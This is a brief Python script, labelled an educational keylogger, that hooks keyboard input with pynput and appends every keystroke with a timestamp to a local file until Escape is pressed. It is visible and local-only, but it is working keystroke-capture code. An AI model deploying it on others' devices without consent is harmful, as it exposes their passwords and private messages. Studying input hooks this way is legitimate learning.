"""
Educational Keylogger
For learning OS input hooks and logging only.
DO NOT use without consent.
"""

from pynput import keyboard
from datetime import datetime

LOG_FILE = "keylog.txt"

def on_press(key):
    with open(LOG_FILE, "a") as f:
        time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            f.write(f"{time} - {key.char}\n")
        except AttributeError:
            f.write(f"{time} - [{key}]\n")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped by user.")
        return False  # Stop listener

print("===================================")
print(" Educational Keylogger Started ")
print(" Press ESC to stop logging ")
print("===================================")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
